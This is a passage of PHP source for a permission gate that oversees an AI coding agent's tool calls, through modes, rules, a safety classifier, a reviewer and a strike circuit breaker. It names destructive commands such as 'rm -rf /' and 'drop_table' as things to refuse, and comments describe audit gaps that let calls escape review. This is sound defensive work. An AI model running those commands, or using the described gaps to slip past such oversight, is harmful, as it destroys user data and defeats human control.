     *        (a sub-agent's gate, an embedder) has the reviewer judge the
     *        call alone.
     */
    public function evaluate(ToolCall $call, ?string $projectRoot = null, ?string $sessionId = null): PermissionDecision
    {
        $decision = $this->decide($call, commitAutoStrikes: true, argumentsKnown: true, projectRoot: $projectRoot, sessionId: $sessionId);
        if ($this->asking !== null && $this->asksInstead($decision, $call->name)) {
            $decision = $this->asking->evaluate($call, $projectRoot, $sessionId);
            $this->forcedAsk = $decision === PermissionDecision::Ask && ($this->forcedAsk || $this->asking->forcedAsk);
        }
        if ($this->beside === null || $decision === PermissionDecision::Deny) {
            return $decision;
        }

        $other = $this->beside->evaluate($call, $projectRoot, $sessionId);
        if ($other === PermissionDecision::Allow) {
            return $decision;
        }
        $this->forcedAsk = $other === PermissionDecision::Ask && ($this->forcedAsk || $this->beside->forcedAsk);
        $this->lastAutoReason = $this->beside->lastAutoReason ?? $this->lastAutoReason;

        return $other;
    }

    /**
     * What {@see evaluate()} would answer for a call that has not been made —
     * a command a plan declares, judged before the plan runs. The counters and
     * marks of the real calls stay as they are. Null when only the `auto`
     * reviewer could tell: it is a paid model call, and a forecast makes none.
     */
    public function foresee(ToolCall $call, ?string $projectRoot = null): ?PermissionDecision
    {
        $decision = $this->foreseeInMode($call, $projectRoot);
        if ($this->beside === null || $decision === PermissionDecision::Deny) {
            return $decision;
        }
        $other = $this->beside->foreseeInMode($call, $projectRoot);

        return match (true) {
            $other === PermissionDecision::Deny => $other,
            $other === null || $decision === null => null,
            default => $other === PermissionDecision::Allow ? $decision : $other,
        };
    }

    /** {@see foresee()} by the mode of this gate alone. */
    private function foreseeInMode(ToolCall $call, ?string $projectRoot): ?PermissionDecision
    {
        if ($this->mode === PermissionMode::Auto && $this->reviewer !== null
            && $this->evaluateRules($call, argumentsKnown: true, projectRoot: $projectRoot) === null
            && !$this->isReadOnlyTool($call) && !$this->isAutoAllowedReadOnlyBash($call, $projectRoot)) {
            return null;
        }

        $decision = (clone $this)->decide($call, commitAutoStrikes: true, argumentsKnown: true, projectRoot: $projectRoot);

        return $this->asking !== null && $this->asksInstead($decision, $call->name) ? $this->asking->foreseeInMode($call, $projectRoot) : $decision;
    }

    /**
     * Would this gate refuse a tool a definition merely DECLARES?
     *
     * The read-only half of this class, for a caller holding a declaration
     * rather than a call: a workflow stage's `tools: [Bash, Write]`, an agent
     * preset's allow-list — untrusted text naming capability the session's own
     * policy may refuse. Answers `true` only for {@see PermissionDecision::Deny};
     * an `Ask` is not a refusal, because settling one needs the blocking
     * permission prompt and a caller that cannot show one must not turn "would
     * have asked" into "no".
     *
     * DOES NOT MUTATE, and that is the whole reason it exists rather than
     * callers using {@see evaluate()} with a name-only {@see ToolCall}: doing
     * that in `Auto` reset the strike counter (see {@see ToolDeclaration} for
     * the measured sequence).
     *
     * Exactly what a declaration can and cannot be refused by, because an
     * over-claimed check is worse than an absent one:
     *
     * - Name-pattern rules DO apply, in every mode: an explicit
     *   `Deny Bash` / `Deny Bash*` / `Deny mcp__git__*` refuses the
     *   declaration. This is the ONLY refusal available under `Auto`.
     * - Argument-sensitive rules (`Bash(rm *)`) cannot match: a declaration has
     *   no arguments. Left to the call site that has them. TRUE BY
     *   CONSTRUCTION since the matcher moved to {@see PermissionRule}, which
     *   takes an explicit `$argumentsKnown` and is passed `false` from here —
     *   before that it was true only because no argument-scoped pattern matched
     *   anything at all, anywhere. {@see PermissionRule::matches()} carries the
     *   cost argument for choosing this over refusing the declaration.
     * - The `rm -rf /` breaker cannot fire either, for the same reason — it
     *   reads `arguments['command']`.
     * - `Plan` refuses `Edit`, `Write` and every `mcp__*` declaration, but NOT
     *   `Bash`: Plan allows a `Bash` call whose command
     *   {@see isPlanReadOnlyBash()} proves read-only (`git log`, `grep -rn`)
     *   and denies every other one, so the verdict lives in the command — which
     *   a declaration does not have. Refusing the name would refuse the
     *   read-only uses too; each real call is judged when it arrives.
     * - `DontAsk` refuses every declaration that is not a read-only tool —
     *   `WebFetch` included since audit F-P6, even when a
     *   `WebFetch(domain:…)` allow rule would grant some real calls: that
     *   rule is argument-scoped, so it cannot match a declaration (the same
     *   cost `Allow Bash(git *)` has always had for a `Bash` declaration).
     * - `Auto` refuses NOTHING through its mode evaluator, and this is
     *   structural rather than an oversight: Auto's judgement is
     *   {@see SafetyClassifier}'s, and the classifier reads the call's
     *   ARGUMENTS — the command, the write target, the URL — which a
     *   declaration does not have. A declaration under Auto is therefore only
     *   refusable by a Deny rule (above). Auto's real enforcement is per-call,
     *   at whichever layer runs the call, through {@see evaluate()}.
     * - `Default` / `AcceptEdits` refuse nothing (they `Ask`), and
     *   `BypassPermissions` refuses nothing by definition.
     *
     * TAKES NO PROJECT ROOT, AND NEEDS NONE — not a gap left for later (audit
     * F-J3 once listed it as one). A root changes how a PATH subject is
     * spelled, and a declaration has no subject to spell: the only rules that
     * read a path are argument-scoped, which never match here (above), and
     * the two evaluators that resolve a write target (`accept-edits`, `auto`)
     * answer a declaration with `Ask` or nothing at all. Every refusal this
     * method can return comes from a tool NAME, which no root re-spells.
     * Pinned by PermissionGateDeclarationRootTest.
     */
    public function refuses(ToolDeclaration $declaration): bool
    {
        return $this->decide(
            $declaration->asNamedCallForGateOnly(),
            commitAutoStrikes: false,
            argumentsKnown: false,
        ) === PermissionDecision::Deny || $this->beside?->refuses($declaration) === true;
    }

    /**
     * Could this gate answer `Ask` for SOME call a declaration admits?
     *
     * The other read-only question about a declaration, for a caller that has
     * to know whether a run can put a permission question before it starts —
     * the `Workflow` tool forks a parallel stage agent out of the turn's
     * process only when it cannot ask, because a question asked below the
     * turn child has no approver and fails closed (workflow-update P2-1;
     * {@see \SugarCraft\Code\Agents\AskFreeGrant}). `true` is the SAFE answer
     * here, so every judgement this method cannot make from the declaration
     * alone resolves to `true`. {@see askReason()} says why.
     */
    public function wouldAsk(ToolDeclaration $declaration): bool
    {
        return $this->askReason($declaration) !== null;
    }

    /**
     * Why some call admitted by $declaration could be answered `Ask` — or
     * null when no call it admits can be. The reason is literal English,
     * naming the rule (`an Ask rule "Read(*.env)" covers some Read calls`) or
     * the mode (`the "default" mode asks for Bash`) responsible.
     *
     * WHAT A DECLARATION ADMITS. A bare name (`Bash`) admits every call to
     * that tool. An argument-scoped one (`Bash(vendor/bin/phpunit *)`, the
     * shape an agent's `tools:` grant takes) admits exactly the calls an
     * `Allow` rule with that pattern would grant. A NAME GLOB (`mcp__git__*`)
     * is not resolved against a tool roster this class does not hold: it is
     * presumed to ask unless the mode is `bypass-permissions`.
     *
     * HOW IT IS JUDGED — the order {@see decide()} applies, each step asked
     * "for every admitted call" or "for some admitted call":
     *
     * - `bypass-permissions`: nothing asks. An Ask rule falls through to the
     *   mode there, and the mode allows.
     * - The channel scope, what the person may use, or a skill's turn deny that covers the whole
     *   declaration: every call is refused, so none is asked.
     * - Configured rules, first match wins. A rule that covers the WHOLE
     *   declaration settles it (a name-only rule, or one whose argument
     *   pattern is the declaration's own, whitespace-normalised): `Allow` /
     *   `Deny` → no question, `Ask` → a question unless an "always" answer
     *   covers it. A rule that covers only SOME calls (`Ask Bash(git *)` for a
     *   bare `Bash`) asks for those, so an `Ask` one answers `true` and an
     *   `Allow`/`Deny` one leaves the rest to the next rule. Argument-pattern
     *   SUBSUMPTION is not attempted: `Allow Bash(vendor/bin/*)` does not
     *   cover a `Bash(vendor/bin/phpunit *)` declaration here, because the
     *   matcher's segment and path readings make glob containment a claim
     *   this method cannot prove — and an unproven "no" is the unsafe one.
     * - The mode, for calls no rule settled: `default` / `accept-edits` ask
     *   for everything outside the read-only class (their grants — read-only
     *   shell lines, in-root edits — cover only some calls); `plan` asks for a
     *   tool it neither allows nor denies by name, and for a `Bash` line with
     *   `git` in another repository; `dont-ask` never
     *   asks; `auto` judges every non-read call per call (classifier,
     *   reviewer, strike breaker) and, without a classifier, asks for
     *   everything — so it answers `true` for all of them, and for reads too
     *   when the reviewer's `autoReviewScope` is `all`. A no-ask tool asks in
     *   no mode — `SendMessage` excepted, whose `session:` target is a
     *   question by its arguments.
     * - An `Ask` is turned into `Allow` by a remembered "always" answer or a
     *   skill's turn grant that covers the whole declaration — except where
     *   decide() forces the question: keystrokes typed into a terminal
     *   (`ShellSend`, `PtyRun` steps) and `auto`'s security findings.
     *
     * WHAT IT CANNOT SEE, because none of it is the gate: a hook that asks on
     * its own ({@see \SugarCraft\Code\Hooks\BuiltIn\ProtectFilesHook}'s
     * policy-file writes, a user `PreToolUse` script). A caller that acts on
     * a "no" must keep such a question failing closed.
     *
     * DOES NOT MUTATE — the {@see refuses()} law: no strike counter, no
     * auto reason, no forced-ask mark is read from or written to a real call.
     */
    public function askReason(ToolDeclaration $declaration): ?string
    {
        $reason = $this->askReasonInMode($declaration);
        if ($reason !== null || ($this->beside === null && $this->asking === null)) {
            return $reason;
        }

        // The session's own gate does not know that the person may not use it at all.
        $tool = (new PermissionRule($declaration->name, PermissionAction::Allow))->toolNamePattern();
        if ($this->access?->refusesEveryCallTo($tool) === true) {
            return null;
        }
        if ($this->asking !== null && $this->asksInstead(PermissionDecision::Allow, $tool)) {
            $reason = $this->asking->askReason($declaration);
        }

        return $reason ?? $this->beside?->askReason($declaration);
    }

    /** {@see askReason()} by the mode of this gate alone. */
    private function askReasonInMode(ToolDeclaration $declaration): ?string
    {
        if ($this->mode->isBypass()) {
            return null;
        }

        $raw = $declaration->name;
        $why = PermissionRule::patternRejectionReason($raw);
        if ($why !== null) {
            return sprintf('"%s" is not a tool pattern this gate can judge (it %s)', $raw, $why);
        }
        $parsed = new PermissionRule($raw, PermissionAction::Allow);
        $name = $parsed->toolNamePattern();
        $scope = $parsed->argumentPattern();

        if (strpbrk($name, '*?[') !== false) {
            return sprintf('"%s" is a name pattern, and a tool it names may ask', $name);
        }

        if ($this->channelScope?->refusesEveryCallTo($name) === true || $this->access?->refusesEveryCallTo($name) === true) {
            return null;
        }
        if (self::declarationCoveredBy($this->turnDenyRules, $name, $scope)) {
            return null;
        }

        // ShellSend types by name; PtyRun types whenever its call carries
        // steps, which a declaration cannot rule out. Auto's security findings
        // force their question too. A forced Ask is never answered by an
        // "always" grant ({@see decide()}).
        $forced = $name === \SugarCraft\Code\Tools\BuiltIn\ShellSend::NAME
            || $name === 'PtyRun'
            || $this->mode === PermissionMode::Auto;
        $answered = !$forced
            && (self::declarationCoveredBy($this->sessionRules, $name, $scope)
                || self::declarationCoveredBy($this->turnAllowRules, $name, $scope));

        foreach ($this->rules as $rule) {
            if (!self::ruleNamesTool($rule, $name)) {
                continue;
            }
            $whole = self::ruleCoversScope($rule, $scope);
            if ($rule->action !== PermissionAction::Ask) {
                if ($whole) {
                    return null;
                }
                continue;
            }
            if (!$answered) {
                return sprintf(
                    'an Ask rule "%s" covers %s',
                    $rule->pattern,
                    $whole ? $name : sprintf('some %s calls', $name),
                );
            }
            if ($whole) {
                return null;
            }
        }

        // The NAME half alone: an evaluator below must never see a scope it
        // could mistake for the call's arguments.
        $named = new ToolCall($name);
        if ($name !== SendMessageTool::NAME && $this->isNoAskTool($named)) {
            return null;
        }

        $modeAsks = match ($this->mode) {
            PermissionMode::Default, PermissionMode::AcceptEdits => !$this->isReadOnlyTool($named),
            // A `git` that would run in another repository is asked about.
            PermissionMode::Plan => $name === 'Bash' || $this->evaluatePlan($named, argumentsKnown: false) === PermissionDecision::Ask,
            PermissionMode::Auto => $this->classifier === null
                || !$this->isReadOnlyTool($named)
                || ($this->reviewer !== null && self::autoReviewScope() === 'all'),
            PermissionMode::DontAsk, PermissionMode::BypassPermissions => false,
        };
        if (!$modeAsks || $answered) {
            return null;
        }

        return $this->mode === PermissionMode::Auto
            ? sprintf('the "auto" mode judges each %s call and may ask', $name)
            : sprintf('the "%s" mode asks for %s', $this->mode->value, $name);
    }

    /**
     * Does $rule's tool-name half bind a call to $name — the same binding
     * {@see PermissionRule::matches()} applies, shell and patch proxies for a
     * restrictive rule included? Asked of the rule with its argument half
     * dropped, so the name decides alone.
     */
    private static function ruleNamesTool(PermissionRule $rule, string $name): bool
    {
        return (new PermissionRule($rule->toolNamePattern(), $rule->action))
            ->matches(new ToolCall($name), argumentsKnown: false);
    }

    /**
     * Does $rule match EVERY call a declaration scoped by $scope admits,
     * given that its name binds? Only a name-only rule, or one whose
     * argument pattern is the declaration's own (whitespace-normalised, as
     * the matcher normalises) — see {@see askReason()} on subsumption.
     */
    private static function ruleCoversScope(PermissionRule $rule, ?string $scope): bool
    {
        $pattern = $rule->argumentPattern();
        if ($pattern === null) {
            return true;
        }

        $norm = static fn (string $s): string => trim((string) preg_replace('/\s+/', ' ', $s));

        return $scope !== null && $norm($pattern) === $norm($scope);
    }

    /** @param array<PermissionRule> $rules */
    private static function declarationCoveredBy(array $rules, string $name, ?string $scope): bool
    {
        foreach ($rules as $rule) {
            if (self::ruleNamesTool($rule, $name) && self::ruleCoversScope($rule, $scope)) {
                return true;
            }
        }

        return false;
    }

    /**
     * The one copy of the decision path, shared by both entry points.
     *
     * Shared rather than duplicated because the alternative — a second
     * "read-only" evaluator with its own mode table — is a policy that drifts
     * from the enforced one silently, and a security check that no longer
     * matches the thing it claims to predict is worse than no check.
     *
     * @param bool $commitAutoStrikes Whether an Auto-mode outcome may be
     *        recorded in the circuit-breaker counters. TRUE only for a real
     *        call: {@see evaluate()} passes true, {@see refuses()} passes
     *        false.
     * @param bool $argumentsKnown Whether `$call`'s arguments are the real
     *        ones. FALSE only for the {@see refuses()} path, whose `$call` is a
     *        name synthesised from a {@see ToolDeclaration} — arguments that are
     *        not absent but UNKNOWABLE, and the two have to be told apart
     *        because {@see PermissionRule::matches()} fails CLOSED on an absent
     *        subject and must not do so on an unknowable one. Both flags carry
     *        the same distinction (real call vs. hypothetical) into different
     *        subsystems, which is why they are separate parameters rather than
     *        one: an Auto strike is about STATE, this is about EVIDENCE.
     * @param string|null $projectRoot see {@see evaluate()}. The rules read
     *        it, and so do the two evaluators that judge a WRITE TARGET —
     *        `accept-edits` granting an in-root `Edit`/`Write` and `auto`
     *        classifying one ({@see WritePathScope}). Every other evaluator
     *        judges a tool KIND or a command, not a resolved path.
     */
    private function decide(
        ToolCall $call,
        bool $commitAutoStrikes,
        bool $argumentsKnown,
        ?string $projectRoot = null,
        ?string $sessionId = null,
    ): PermissionDecision {
        // The reason and the forced-ask mark describe ONE real call; a
        // declaration (refuses()) must leave them as the last real call left
        // them, like every other piece of auto state.
        if ($commitAutoStrikes) {
            $this->lastAutoReason = null;
            $this->lastChannelReason = null;
            $this->lastAccessReason = null;
            $this->forcedAsk = false;
        }

        // 0. Circuit breaker: `rm -rf /` / `rm -rf ~` is refused unconditionally,
        // in every mode, before rules are considered — no Allow rule and no mode
        // (including BypassPermissions) can talk this gate into a self-destruct.
        if (RmRfFloor::isRmRfRootOrHome($call)) {
            return PermissionDecision::Deny;
        }

        // 0.5 Channel tool scope (code-chat D6): the policy the operator wrote
        // for the channel, group, or sender this session answers to, resolved
        // at admission. Like the breaker above and a skill's turn denies, this
        // refuses BEFORE rules and before every mode — an operator's channel
        // allowlist is not something a stale permissive Allow rule or
        // `bypass-permissions` can talk past. It can only RESTRICT: a name the
        // scope allows falls through to the chain below, where a configured
        // Deny still speaks. The reason is written only on a real call, never
        // on a declaration, exactly like the auto reason.
        if ($this->channelScope !== null && ($channelWhy = $this->channelScope->verdictForCall($call)) !== null) {
            if ($commitAutoStrikes) {
                $this->lastChannelReason = $channelWhy;
            }

            return PermissionDecision::Deny;
        }

        // 0.6 What the person this is done for may use, on the same footing. A
        // declaration is refused only when no call of the tool could be theirs;
        // the calls come back here with their arguments.
        if ($this->access !== null) {
            $accessWhy = $argumentsKnown ? $this->access->refusal($call, $projectRoot) : null;
            if ($accessWhy !== null || (!$argumentsKnown && $this->access->refusesEveryCallTo($call->name))) {
                if ($commitAutoStrikes) {
                    $this->lastAccessReason = $accessWhy;
                }

                return PermissionDecision::Deny;
            }
        }

        // A call that types keystrokes into a live terminal (PtyRun steps,
        // and every ShellSend —) is a question every time in
        // every non-bypass mode: typed input can open a shell the spawned
        // `command` never mentions, so no session answer — minted from the
        // command alone — can cover it. Mark it forced so the session
        // fallback below is skipped and the modal badge lights up; an
        // explicit rule that covers command AND every step still answers
        // first (rules run before the mode below, and Allow rules are
        // exact-text). ShellSend needs no step-text test: every call to it
        // IS typing, by name — the design's keystroke rule includes it.
        $typesKeystrokes = ShellSubjectTools::stepTexts($call->name, $call->arguments) !== []
            || $call->name === \SugarCraft\Code\Tools\BuiltIn\ShellSend::NAME;
        // The state write is for a REAL call only: a declaration probe
        // (refuses()) must not leave the modal badge or reason of the last
        // real call changed. The verdict itself rides the local flag.
        if ($typesKeystrokes && $commitAutoStrikes) {
            $this->forcedAsk = true;
            $this->lastAutoReason = 'types keystrokes into a live terminal, which always asks';
        }

        // 1. Check explicit rules first (highest priority), then 2. the
        // mode-specific logic; 3. a session "always" can only answer an Ask.
        $fromRules = $this->evaluateRules($call, $argumentsKnown, $projectRoot);

        // BYPASS ALLOW-ALL (owner ruling 2026-10-06): a user ASK rule is a
        // deferred question, not a refusal, and `bypass-permissions` is the
        // mode whose operator has answered every question in advance — so
        // under bypass an Ask from the rule layer falls through to
        // evaluateMode(), which Allows. A DENY rule returns Deny, never Ask,
        // from evaluateRules() and is structurally untouched: deny beats mode,
        // exactly as the step-0 breaker above it does.
        if ($fromRules === PermissionDecision::Ask && $this->mode->isBypass()) {
            $fromRules = null;
        }

        // R-EXT-1 (C-EXT-2.b): a skill's `disallowed-tools` refuses BEFORE the
        // mode speaks — deny beats mode, exactly as a configured Deny and the
        // step-0 breaker do, so an acceptEdits/bypass/dontAsk turn that loaded
        // the skill still cannot reach the tool it names, and a configured
        // `Ask` is taken away rather than asked (that is what removing a tool
        // for the turn means). It does NOT reach past the rules layer's own
        // first-match ANSWER: `Ask Bash(git *)` is a question, and a Deny from
        // the settings file is already the answer. The breaker above it and a
        // configured Deny below are structurally untouched.
        if (($fromRules === null || $fromRules === PermissionDecision::Ask) && $this->turnDenies($call, $argumentsKnown, $projectRoot)) {
            return PermissionDecision::Deny;
        }

        $decision = $fromRules
            ?? $this->evaluateMode($call, $commitAutoStrikes, $argumentsKnown, $projectRoot, $sessionId);

        // A security finding's question is put every time (SECURITY_CATEGORIES):
        // "always allow Bash(curl *)" answered an earlier, different call.
        // Keystroke-typing (above) earns the same respect in every mode.
        $forced = ($commitAutoStrikes && $this->forcedAsk) || $typesKeystrokes;

        return $decision === PermissionDecision::Ask && !$forced
            && ($this->sessionAllows($call, $argumentsKnown, $projectRoot) || $this->turnAllows($call, $argumentsKnown, $projectRoot))
            ? PermissionDecision::Allow
            : $decision;
    }

    /**
     * Mode-specific logic — step 2 of {@see decide()}.
     */
    private function evaluateMode(
        ToolCall $call,
        bool $commitAutoStrikes,
        bool $argumentsKnown,
        ?string $projectRoot,
        ?string $sessionId = null,
    ): PermissionDecision {
        // A no-ask tool writes only harness-owned state (the memory
        // directories, the context ledger, the todo list), so every mode lets it run: a prompt would protect
        // nothing, and before the TUI can answer an Ask it would be a deny.
        // Rules were already consulted in decide(), so a Deny rule still wins.
        if ($this->isNoAskTool($call)) {
            return PermissionDecision::Allow;
        }

        // S-T03: a command past the length door is never reasoned about (the
        // ShellWords parse, dequoted re-scan and read-only walk cost ~2.5 s at
        // 1 MB, and no human reviews a megabyte of shell anyway). The modes
        // that would have asked or classified ask, naming the size; Plan,
        // DontAsk and Bypass keep their own verdicts, which already refuse or
        // grant without that reasoning.
        if ($commitAutoStrikes
            && ($size = self::oversizedCommand($call)) !== null
            && ($this->mode === PermissionMode::Default
                || $this->mode === PermissionMode::AcceptEdits
                || ($this->mode === PermissionMode::Auto && $this->classifier !== null))
        ) {
            $this->lastAutoReason = "the command is {$size} bytes, past the " . self::MAX_REASONED_COMMAND_BYTES
                . '-byte limit the gate will analyse, so it always asks';

            return PermissionDecision::Ask;
        }

        return match ($this->mode) {
            PermissionMode::Default => $this->evaluateDefault($call, $projectRoot),
            PermissionMode::AcceptEdits => $this->evaluateAcceptEdits($call, $projectRoot),
            PermissionMode::Plan => $this->evaluatePlan($call, $argumentsKnown, $projectRoot),
            PermissionMode::Auto => $commitAutoStrikes
                ? $this->evaluateAuto($call, $projectRoot, $sessionId)
                : $this->autoDeclarationDecision(),
            // P2B.S4: DontAsk and BypassPermissions have dedicated evaluators
            PermissionMode::DontAsk => $this->evaluateDontAsk($call),
            PermissionMode::BypassPermissions => $this->evaluateBypassPermissions($call),
        };
    }

    /**
     * The configured RULES' verdict on $call — the first matching rule's
     * action, or null when none matches — and nothing else: no mode, no
     * breaker, no session grant, no strike counter.
     *
     * Read-only, for a caller acting on the USER's behalf that still has to
     * honour a policy the user wrote: the `@url` mention (roadmap 5.8) fetches
     * a page the user typed, so the mode's questions do not apply, but a
     * `Deny WebFetch(domain:intranet.example)` rule is the user's own word that
     * the page must not be fetched at all.
     */
    public function ruleDecision(ToolCall $call): ?PermissionDecision
    {
        return $this->evaluateRules($call, argumentsKnown: true, projectRoot: null);
    }

    /**
     * Check rules in order; first match wins.
     *
     * @param bool $argumentsKnown threaded straight through to
     *        {@see PermissionRule::matches()} — see {@see decide()} for why the
     *        two entry points differ on it.
     * @param string|null $projectRoot threaded through likewise; see
     *        {@see evaluate()}.
     */
    private function evaluateRules(ToolCall $call, bool $argumentsKnown, ?string $projectRoot): ?PermissionDecision
    {
        $rule = $this->matchingRule($call, $argumentsKnown, $projectRoot);

        return $rule === null ? null : $this->actionToDecision($rule->action);
    }

    /**
     * The configured rule that decides this call, first match wins, or null.
     * Shared by {@see evaluateRules()} and {@see explainRule()} so the rule an
     * explanation names is the rule the gate actually applies.
     */
    private function matchingRule(ToolCall $call, bool $argumentsKnown, ?string $projectRoot): ?PermissionRule
    {
        foreach ($this->rules as $rule) {
            if ($rule->matches($call, $argumentsKnown, $projectRoot)) {
                return $rule;
            }
        }

        return null;
    }

    /**
     * The rule that answers a call if one does, read-only: the configured rules
     * first, then the turn's skill grants and this session's remembered grants,
     * in the order the gate consults them. Null means no rule speaks and the
     * mode decides. Like {@see rules()}, it never touches the circuit-breaker
     * state, so an explanation cannot reset a strike run.
     */
    public function explainRule(ToolCall $call, ?string $projectRoot = null): ?PermissionRule
    {
        $configured = $this->matchingRule($call, true, $projectRoot);
        if ($configured !== null) {
            return $configured;
        }
        foreach ([...$this->turnDenyRules, ...$this->turnAllowRules, ...$this->sessionRules] as $rule) {
            if ($rule->matches($call, true, $projectRoot)) {
                return $rule;
            }
        }

        return null;
    }

    /**
     * Whether a remembered session grant answers this call. The rules are
     * `Allow`s, so {@see PermissionRule::matches()} applies the permissive
     * arm: every command of a chain must match, a substitution or a writing
     * redirection grants nothing, and an unknowable subject (a declaration)
     * never matches. Failing that, a `Bash` chain joined by `|`/`&&`/`||` is
     * covered when each of its commands is, by some grant or the read-only
     * set ({@see SessionPermissionMemo::coversBySegments()}). Judged on {@see SessionPermissionMemo::grantArguments()} —
     * the call without a leading in-project `cd <dir> &&`, the form the grant
     * was remembered in — and only here: the configured rules and the mode
     * above judged the line as written.
     */
    private function sessionAllows(ToolCall $call, bool $argumentsKnown, ?string $projectRoot): bool
    {
        if ($this->sessionRules === []) {
            return false;
        }
        $call = new ToolCall(
            $call->name,
            SessionPermissionMemo::grantArguments($call->name, $call->arguments, $projectRoot === '' ? null : $projectRoot),
            $call->id,
        );
        foreach ($this->sessionRules as $rule) {
            if ($rule->matches($call, $argumentsKnown, $projectRoot)) {
                return true;
            }
        }

        // Per part (user decision 2026-10-11): a chain each command of which
        // a DIFFERENT grant — or the read-only set — covers.
        return $argumentsKnown && SessionPermissionMemo::coversBySegments(
            $this->sessionRules,
            $call,
            $projectRoot,
            $this->readOnlyAutoAllow(),
        );
    }

    /**
     * Whether the turn's active skills pre-approved this call
     * ({@see withTurnGrants()}, R-EXT-1). Matching is AS WRITTEN: a plain
     * first-match over the granted rules, with none of the session machinery —
     * no {@see SessionPermissionMemo::grantArguments()} rewrite and no
     * {@see SessionPermissionMemo::coversBySegments()} chain widening. Those
     * exist because a remembered grant was earned by seeing one real command
     * and should stretch to its in-project `cd` and its covered chain; a
     * skill's `allowed-tools: Bash(git *)` was never earned by watching
     * anything, it is a sentence in a file, and honouring it as-written is
     * honouring it as the author spelled it. The permissive arm of
     * {@see PermissionRule::matches()} still applies, so a chain with a
     * non-matching or writing part grants nothing, and a declaration (no
     * knowable arguments) matches nothing argument-scoped.
     */
    private function turnAllows(ToolCall $call, bool $argumentsKnown, ?string $projectRoot): bool
    {
        if ($this->turnAllowRules === []) {
            return false;
        }

        foreach ($this->turnAllowRules as $rule) {
            if ($rule->matches($call, $argumentsKnown, $projectRoot)) {
                return true;
            }
        }

        return false;
    }

    /**
     * Whether the turn's active skills refuse this call outright
     * ({@see withTurnGrants()}, R-EXT-1). Same as-written first-match as
     * {@see turnAllows()}; the deny arm of
     * {@see PermissionRule::matches()} fails closed on an absent subject, so a
     * `Write(src/**)`-style refusal never matches a bare declaration while a
     * `WebFetch`-style name refusal does.
     */
    private function turnDenies(ToolCall $call, bool $argumentsKnown, ?string $projectRoot): bool
    {
        if ($this->turnDenyRules === []) {
            return false;
        }

        foreach ($this->turnDenyRules as $rule) {
            if ($rule->matches($call, $argumentsKnown, $projectRoot)) {
                return true;
            }
        }

        return false;
    }

    private function actionToDecision(PermissionAction $action): PermissionDecision
    {
        return match ($action) {
            PermissionAction::Allow => PermissionDecision::Allow,
            PermissionAction::Deny => PermissionDecision::Deny,
            PermissionAction::Ask => PermissionDecision::Ask,
        };
    }

    // -------------------------------------------------------------------------
    // Mode evaluators
    // -------------------------------------------------------------------------

    /**
     * Default: reads are silent — the read-only tools, and a `Bash` line made
     * entirely of read-only commands ({@see isAutoAllowedReadOnlyBash()}) —
     * everything else prompts.
     */
    private function evaluateDefault(ToolCall $call, ?string $projectRoot): PermissionDecision
    {
        if ($this->isReadOnlyTool($call) || $this->isAutoAllowedReadOnlyBash($call, $projectRoot)) {
            return PermissionDecision::Allow;
        }
        return PermissionDecision::Ask;
    }

    /**
     * AcceptEdits: edits inside the project auto-approve; everything else asks.
     *
     * Two grants, both on contained, unprotected targets (audit F-P4):
     *
     * - the `Edit` and `Write` TOOLS, when {@see WritePathScope::of()} places
     *   their `file_path` strictly inside the project root and off the
     *   protected segments (`.git`, `.candy-code`, `.mcp.json`). With the
     *   root in hand (the live hook chain supplies it) the path is resolved
     *   the way the tool resolves it, symlinks included; without one only a
     *   relative, lexically contained spelling qualifies;
     * - the create-only shell primitives in {@see SCOPED_WRITE_COMMANDS} via
     *   {@see isScopedWriteTool()}.
     *
     * Before F-P4 it was the other way round: `Edit`/`Write` asked — a hard
     * refusal wherever no prompt is attached — while `rm`, `mv` and `cp` on
     * any contained path ran unprompted. `rm`/`mv`/`cp` now ask like every
     * other shell command, and so does `WebFetch`, which left the read-only
     * class in audit F-P6.
     */
    private function evaluateAcceptEdits(ToolCall $call, ?string $projectRoot): PermissionDecision
    {
        // Reads always allow in AcceptEdits, read-only shell lines included
        if ($this->isReadOnlyTool($call) || $this->isAutoAllowedReadOnlyBash($call, $projectRoot)) {
            return PermissionDecision::Allow;
        }

        if (in_array($call->name, self::EDIT_TOOLS, true)) {
            return WritePathScope::of($call->arguments['file_path'] ?? null, $projectRoot) === WritePathScope::INSIDE
                ? PermissionDecision::Allow
                : PermissionDecision::Ask;
        }

        // Roadmap 3.I-3: a patch is granted only when EVERY path it adds,
        // changes, moves to or deletes would be — one path outside or
        // protected asks for the whole call, and so does a patch that does
        // not parse (the tool will refuse it; nothing is lost by asking).
        if ($call->name === ApplyPatch::NAME) {
            return SafetyClassifier::patchScope($call, $projectRoot) === WritePathScope::INSIDE
                ? PermissionDecision::Allow
                : PermissionDecision::Ask;
        }

        // Create-only shell primitives (mkdir, touch, rmdir) on contained paths
        if ($this->isScopedWriteTool($call)) {
            return PermissionDecision::Allow;
        }

        // Everything else (network, shell commands, destructive verbs) asks
        return PermissionDecision::Ask;
    }

    /**
     * The file-editing tools `accept-edits` grants inside the root. Both take
     * the target as `file_path` ({@see PermissionRule::SUBJECT_ARGUMENTS}
     * pins that against the schemas).
     */
    private const EDIT_TOOLS = ['Edit', 'Write', 'NotebookEdit'];

    /**
     * Auto: everything runs gated by SafetyClassifier; circuit breaker triggers Ask after
     * 3 consecutive blocks of the same category OR 20 total blocks in the session
     * (the defaults; {@see autoBreakerLimits()} reads the settings).
     *
     * Roadmap 5.11-2 splits what a classified call becomes: a security finding
     * ({@see SECURITY_CATEGORIES}) Asks; any other category goes to the
     * {@see ExecReviewer} when one is configured — allow, ask, or a deny that
     * counts as a strike — and is otherwise Denied with a strike, as before.
     *
     * The ONLY stateful evaluator in this class, and the reason
     * {@see refuses()} exists: every outcome here is recorded, including the
     * safe one, which resets `$consecutiveBlocks`. That reset is correct for a
     * real call (a safe command genuinely breaks a run of blocked ones) and
     * corrupting for a hypothetical one — hence {@see autoDeclarationDecision()}.
     *
     * An `mcp__*` call ASKS rather than being classified (audit F-P3(b)): its
     * capability is server-defined and invisible from here — `mcp__db__drop_table`
     * ran unprompted under auto — so there is nothing a classifier could read.
     * It is neither a block nor a safe call, so it leaves the breaker's
     * counters exactly as they were: a prompt is not a strike, and an
     * unjudged call must not reset a run of real ones. The one exception is a
     * tool its trusted server declared read-only (roadmap 5.11-1,
     * {@see isReadOnlyMcpTool()}), which is Allowed — equally unclassified, so
     * equally invisible to the breaker.
     *
     * @see SafetyClassifier for the dangerous-action categories.
     */
    private function evaluateAuto(ToolCall $call, ?string $projectRoot, ?string $sessionId = null): PermissionDecision
    {
        // SafetyClassifier is the gatekeeper for Auto mode. Fail CLOSED when it's
        // missing — a misconfigured gate must never silently become "allow everything";
